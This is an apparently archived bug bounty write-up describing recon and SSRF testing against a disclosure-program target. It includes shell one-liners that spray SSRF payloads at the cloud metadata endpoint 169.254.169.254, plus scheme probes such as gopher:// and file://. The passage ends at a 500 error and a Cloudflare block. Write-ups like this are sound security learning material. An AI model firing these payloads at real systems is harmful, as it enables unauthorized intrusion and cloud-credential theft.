# When Life Gave Me a 500 Error, I Found AWS Keys Instead! $$RF

- **Source URL:** https://medium.com/@iski/when-life-gave-me-a-500-error-i-found-aws-keys-instead-rf-b416f8ca68f8?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20250327085442/https://medium.com/@iski/when-life-gave-me-a-500-error-i-found-aws-keys-instead-rf-b416f8ca68f8
- **Fetched:** 2026-12-22
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/9119 (id 9119)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
Member-only story

Free [Link](/@iski/when-life-gave-me-a-500-error-i-found-aws-keys-instead-rf-b416f8ca68f8?sk=6f0684a7c90af3eb0a7cea7dc906b13f)🎈

Hi there!

“Life’s like my bug bounty recon — I search for something valuable, but mostly I find ‘403 Forbidden.’ And just like my life, even the servers gives 500 errrorr to me for no reason .” 😅

After some random scrolling through responsible disclosure programs, I dusted off my tools and jumped into recon with **waybackurls, katana, and gauplus** like an overconfident hacker in a heist movie.

# Step 1: Finding Juicy Endpoints

I needed endpoints, so I ran this fancy command:

`cat sub.txt | sed 's/^.*.com//' | sed 's/?.*//' >> endpoint_path.txt`
Boom! A nice list of potential targets. Next, I filtered the paths to add `/getdata.jsp`

`cat endpoint_path.txt | sed 's/$/\/getdata.jsp/'`
Now, time for some **SSRF magic.** I generated payloads using this:

`xargs -a /root/magicparameter/ssrf.txt -I@ bash -c 'for url in $(cat endpoint_path.txt | sed "s/$/\/getdata.jsp/"); do echo "http://$url?@=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data/";done' | httpx -silent -status-code -content-length -extract-regex`
And just like that, some endpoints reacted!

# Step 2: The Classic Open Redirect Check

I started with a good old open redirect test:

`?url=http://bing.com`
Nothing too spicy. Time to get serious.

# Step 3: SSRF Payloads

I tried various URL schemas like:

```
file://
dict://
ftp://
gopher://
```
But the server was like: **“Nice try, buddy. Not today.”**

So I turned to my trusty **Burp Collaborator** and sent this:

`?url=http://169.254.169.254/latest/meta-data/`
💥 **500 Internal Server Error** 💥

Cloudflare instantly smacked me with a block. **My comeback lasted about 10 minutes.**
